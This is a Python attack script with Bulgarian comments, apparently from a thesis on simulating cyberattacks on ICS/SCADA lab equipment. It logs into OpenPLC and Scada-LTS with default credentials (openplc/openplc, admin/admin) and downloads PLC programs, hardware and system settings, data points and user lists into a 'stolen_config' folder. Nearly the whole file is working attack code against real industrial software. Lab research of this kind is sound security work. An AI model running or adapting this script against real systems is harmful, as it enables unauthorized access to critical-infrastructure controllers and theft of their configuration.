#!/usr/bin/env python3
"""
Атака 6, Фаза 1 — Кражба на конфигурация (T0877 I/O Image, T0873 Project File)
Тактика: TA0100 Collection / TA0110 Persistence.

Дипломна работа: "Симулиране и анализ на кибератаки срещу ICS/SCADA системи".
Изпълнение САМО в изолираната лабораторна мрежа върху собствения стенд.

Механизъм: нападателят използва ПУБЛИЧНО ИЗВЕСТНИ дефолтни креденшъли
(OpenPLC: openplc/openplc, Scada-LTS: admin/admin), логва се и изтегля
конфигурацията. Реалистичен модел — Havex/Dragonfly също използва валидни
креденшъли. Показва, че слабата/дефолтна автентикация е равносилна на
липса на автентикация.

Стартиране:  python3 attack6_phase1_steal.py
Изисква:     requests
"""

import requests
import os

PLC   = "http://192.168.10.10:8080"
SCADA = "http://192.168.10.20:8080"
OUTDIR = "stolen_config"
os.makedirs(OUTDIR, exist_ok=True)
requests.packages.urllib3.disable_warnings()

PLC_USER, PLC_PASS = "openplc", "openplc"
SCADA_USER, SCADA_PASS = "admin", "admin"


def save(name, content):
    path = os.path.join(OUTDIR, name)
    with open(path, "wb") as f:
        f.write(content if isinstance(content, bytes) else content.encode())
    print(f"    [+] запазено: {path}  ({len(content)} bytes)")


# ============ OpenPLC (PLC) ============
print("=" * 60)
print("[PLC] Логин с дефолтни креденшъли openplc/openplc")
print("=" * 60)
plc = requests.Session()
try:
    r = plc.post(f"{PLC}/login",
                 data={"username": PLC_USER, "password": PLC_PASS},
                 timeout=5, allow_redirects=True)
    # Проверка дали логинът мина (dashboard достъпен)
    dash = plc.get(f"{PLC}/", timeout=5)
    if "login" in dash.url.lower() or dash.status_code == 302:
        print("  [-] Логинът НЕ успя (връща към login)")
        plc_ok = False
    else:
        print(f"  [+] Логин успешен! Достъп до OpenPLC dashboard ({len(dash.content)} bytes)")
        plc_ok = True
except Exception as e:
    print(f"  [-] Грешка: {e}")
    plc_ok = False

if plc_ok:
    print("\n[PLC] Изтегляне на конфигурация със сесия...")
    for path, fname in [("/programs", "plc_programs.html"),
                        ("/hardware", "plc_hardware.html"),
                        ("/settings", "plc_settings.html"),
                        ("/monitoring", "plc_monitoring.html"),
                        ("/reload-program", "plc_reload.html")]:
        try:
            r = plc.get(PLC + path, timeout=5)
            print(f"  {path} -> {r.status_code}")
            if r.status_code == 200:
                save(fname, r.content)
        except Exception as e:
            print(f"  {path} -> ГРЕШКА")

    # PLC програмата — OpenPLC я държи в /st_files/ или като download
    print("\n[PLC] Опит за сваляне на .st програмата...")
    for path in ["/download-program", "/st_files/active.st",
                 "/programs/active_program.st"]:
        try:
            r = plc.get(PLC + path, timeout=5)
            if r.status_code == 200 and len(r.content) > 10:
                save("plc_program.st", r.content)
                print(f"    [!] PLC ПРОГРАМА ОТКРАДНАТА от {path}")
                break
            print(f"  {path} -> {r.status_code}")
        except Exception:
            print(f"  {path} -> ГРЕШКА")


# ============ Scada-LTS ============
print("\n" + "=" * 60)
print("[SCADA] Логин с дефолтни креденшъли admin/admin")
print("=" * 60)
scada = requests.Session()
try:
    # Scada-LTS login endpoint (form-based)
    r = scada.post(f"{SCADA}/Scada-LTS/login.htm",
                   data={"username": SCADA_USER, "password": SCADA_PASS},
                   timeout=5, allow_redirects=True)
    # Проверка чрез API
    test = scada.get(f"{SCADA}/Scada-LTS/api/dataSources", timeout=5,
                     allow_redirects=False)
    if test.status_code == 200:
        print(f"  [+] Логин успешен! API достъпен ({len(test.content)} bytes)")
        scada_ok = True
    else:
        print(f"  [-] Логинът НЕ успя (API връща {test.status_code})")
        scada_ok = False
except Exception as e:
    print(f"  [-] Грешка: {e}")
    scada_ok = False

if scada_ok:
    print("\n[SCADA] Изтегляне на конфигурация през API...")
    for path, fname in [("/Scada-LTS/api/dataSources", "scada_datasources.json"),
                        ("/Scada-LTS/api/dataPoints", "scada_datapoints.json"),
                        ("/Scada-LTS/api/systemSettings", "scada_settings.json"),
                        ("/Scada-LTS/api/users", "scada_users.json")]:
        try:
            r = scada.get(SCADA + path, timeout=5)
            print(f"  {path} -> {r.status_code}")
            if r.status_code == 200:
                save(fname, r.content)
        except Exception:
            print(f"  {path} -> ГРЕШКА")

print("\n" + "=" * 60)
print("[+] Фаза 1 завършена. Откраднати файлове в:", OUTDIR)
print("[+] Търси: алармени прагове (15/85/55), Modbus адреси, GPIO карта,")
print("    структура на data points, потребители.")
print("=" * 60)
